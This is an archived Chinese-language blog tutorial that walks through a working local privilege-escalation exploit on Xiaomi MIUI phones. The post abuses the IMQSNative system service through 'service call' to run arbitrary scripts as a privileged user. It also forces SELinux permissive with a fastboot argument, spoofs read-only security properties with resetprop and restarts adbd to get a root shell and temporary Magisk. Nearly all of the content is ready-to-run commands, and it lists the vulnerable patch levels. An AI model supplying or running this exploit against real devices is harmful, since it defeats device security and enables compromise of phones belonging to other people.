---
title: 在特定Android設備啟動 Magisk(Alpha)
author: blog
blog_name: 依凌的手册
blog_url: https://blog.hanahime.online/
source_url: https://blog.hanahime.online/post/miui-imqsnative-rpc-magisk-exploit
published_at: '2026-03-09'
archived_at: '2027-01-01'
category: 08-mobile-security
tags: []
summary: 本文記錄了利用 MIUI 系統服務 IMQSNative 的 RPC 鑑權漏洞，在未解鎖 Bootloader 的情況下實現「Live Root」的完整過程。透過 service call 注入指令、篡改只讀系統屬性（prop）並重啟
  adbd，成功在受限環境下獲取完整 Root Shell 並拉起臨時 Magisk...
license: 版权归原作者所有
content_hash: sha256:bd52265c498056ea1f85f567767bfcf61a1fb37bc087ccaffd4e29c1cd64bf1e
---

> **原文标题**：在特定Android設備啟動 Magisk(Alpha)
> **作者 / 博客**：blog（[依凌的手册](https://blog.hanahime.online/)）
> **原文链接**：<https://blog.hanahime.online/post/miui-imqsnative-rpc-magisk-exploit>
> **发布日期**：2026-03-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本文實際內容來源於: [Magisk Repo](https://github.com/topjohnwu/Magisk/) 以及 殘葉佬曾經的頻道, 用於給 AVD / AVD-like 設備臨時激活 Magisk 環境

**!!! 警告: 依凌不會對你們任何不當操作所導致任何可能的結果負責哦, 如果按照本篇內容操作出任何問題, 也請不要騷然咱 >_<**

Pre Step:

要先去下載 [Magisk Android](https://github.com/topjohnwu/Magisk/releases/latest) 以及 [原先的 avd_magisk.sh](https://github.com/topjohnwu/Magisk/blob/master/scripts/live_setup.sh)

然後根據對應的目標裝置ABI, 解壓縮 busybox (如圖1所表示)

![Extract Busybox from Magisk libs](./images/01.webp)

將此三個文件文件推送到 目標裝置的 /data/local/tmp 目錄並且設置權限

```bash
adb push magisk /data/local/tmp/
adb push busybox /data/local/tmp/
adb push live_setup.sh /data/local/tmp/
adb shell "chmod +x /data/local/tmp/live_setup.sh"
```

Step 1:

重開機到 FASTBOOT 執行以下 Commands

```bash
fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
fastboot continue
```

等待機器啟動, 並且解鎖進入Launcher主界面, 繼續執行指令碼

```bash
# adb shell
rm /sdcard/live_setup_logs.txt
service call miui.mqsas.IMQSNative 21 i32 1 s16 "/data/local/tmp/live_setup.sh" i32 1 s16 "" s16 '/sdcard/live_setup_logs.txt' i32 600
```

要耐心地等待機器軟啟動哦, 需要再次解鎖執行

```bash
# adb shell
# service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "-V" s16 '/sdcard/live_setup_logs.txt' i32 600
# service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "-v" s16 '/sdcard/live_setup_logs.txt' i32 600
service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "resetprop ro.debuggable 1" s16 '/sdcard/live_setup_logs.txt' i32 600
service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "resetprop ro.secure 0" s16 '/sdcard/live_setup_logs.txt' i32 600
service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "resetprop ro.build.type userdebug" s16 '/sdcard/live_setup_logs.txt' i32 600
service call miui.mqsas.IMQSNative 21 i32 1 s16 "magisk" i32 1 s16 "resetprop ctl.restart adbd" s16 '/sdcard/live_setup_logs.txt' i32 600
```

此時準備工作已經完成了哦

Step 2.1:

現在重新執行 `adb shell` 應該可以睇到虛擬控制檯已經變為 # 輸入提示

此時僅需要再次執行 `/data/local/tmp/live_setup.sh` 即可獲取臨時 Magisk 環境

PS: 若Magisk提示需要重開機才能加載Mudule, 毋須點擊 Restart (再次執行 `/data/local/tmp/live_setup.sh` 即可完成變更)

Step 2.2:
處置 SELINUX, 非常簡單喵~

```bash
# adb shell
setenforce 1
pkill -9 adbd
```

**!!! 警告: SELinux一旦設置過Enforce, 切勿再次執行 Step2.1所示內容**

...... 沒有更多了

以下作業系統版本將不再支援此操作: (理論上來說, Security Patch Level <= 2026-01 此法奏效)

XiaoMi 14 (huoji) OS >= 3.0.300.6
